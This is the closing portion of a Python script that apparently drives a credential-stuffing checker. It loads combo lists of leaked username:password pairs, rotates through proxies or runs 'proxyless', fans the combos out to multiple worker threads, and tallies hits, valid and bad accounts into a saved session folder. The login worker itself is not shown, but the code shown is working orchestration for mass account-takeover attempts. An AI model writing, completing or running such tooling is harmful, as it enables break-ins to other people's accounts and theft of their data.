        threads = 10

    kw_raw = ask("keywords", "blank = file")
    if kw_raw == "blank = file":
        kw_raw = None
    inline = parse_keywords(kw_raw)
    if inline:
        keywords = inline
        print(f"  {C_INFO}➜ using keywords:{C_END} {C_MAIN}{', '.join(keywords)}{C_END}")
    else:
        keywords = file_kws
        print(f"  {C_INFO}➜ using file keywords:{C_END} {C_MAIN}{len(keywords)}{C_END}")

    combos = load_lines(combo_path)
    if not combos:
        print(f"  {C_ERR}✘ no combos{C_END}")
        time.sleep(2)
        return

    proxies = []
    if proxy_path and os.path.exists(proxy_path):
        for p in load_lines(proxy_path):
            parsed = parse_proxy(p)
            if parsed:
                proxies.append(parsed)
    if proxies:
        print(f"  {C_INFO}➜ proxies:{C_END} {C_MAIN}{len(proxies)}{C_END}")
    else:
        print(f"  {C_WARN}➜ proxyless mode{C_END}")

    print(f"  {C_INFO}➜ combos:{C_END} {C_MAIN}{len(combos)}{C_END}")
    print(f"  {C_INFO}➜ threads:{C_END} {C_MAIN}{threads}{C_END}")
    print()
    print(f"{C_MAIN}{'═' * 70}{C_END}")
    print()

    q = queue.Queue()
    for c in combos:
        q.put(c)

    start_time = time.time()

    threading.Thread(target=progress_thread, daemon=True).start()

    ts = []
    for _ in range(threads):
        t = threading.Thread(target=worker, args=(q, proxies, keywords), daemon=True)
        t.start()
        ts.append(t)
    for t in ts:
        t.join()

    elapsed = time.time() - start_time
    print(f"\n\n{C_MAIN}{'═' * 70}{C_END}")
    print(f"  {C_HIT}✔ hits    {C_END}{C_WHITE}{hits_count}{C_END}")
    print(f"  {C_HIT}✔ valid   {C_END}{C_WHITE}{valid_count}{C_END}")
    print(f"  {C_ERR}✘ bad     {C_END}{C_WHITE}{bad_count}{C_END}")
    print(f"  {C_WARN}◇ fail    {C_END}{C_WHITE}{fail_count}{C_END}")
    print(f"  {C_INFO}chk     {C_END}{C_WHITE}{checked}{C_END}  {C_DIM}│{C_END}  {C_INFO}time{C_END} {C_WHITE}{elapsed:.1f}s{C_END}")
    print(f"  {C_DIM}📁 saved  {C_END}{C_INFO}{session_dir()}{C_END}")
    print(f"{C_MAIN}{'═' * 70}{C_END}")
    print_footer()
    input(f"\n  {C_DIM}press enter to exit...{C_END}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n  {C_WARN}exiting{C_END}")
        sys.exit(0)
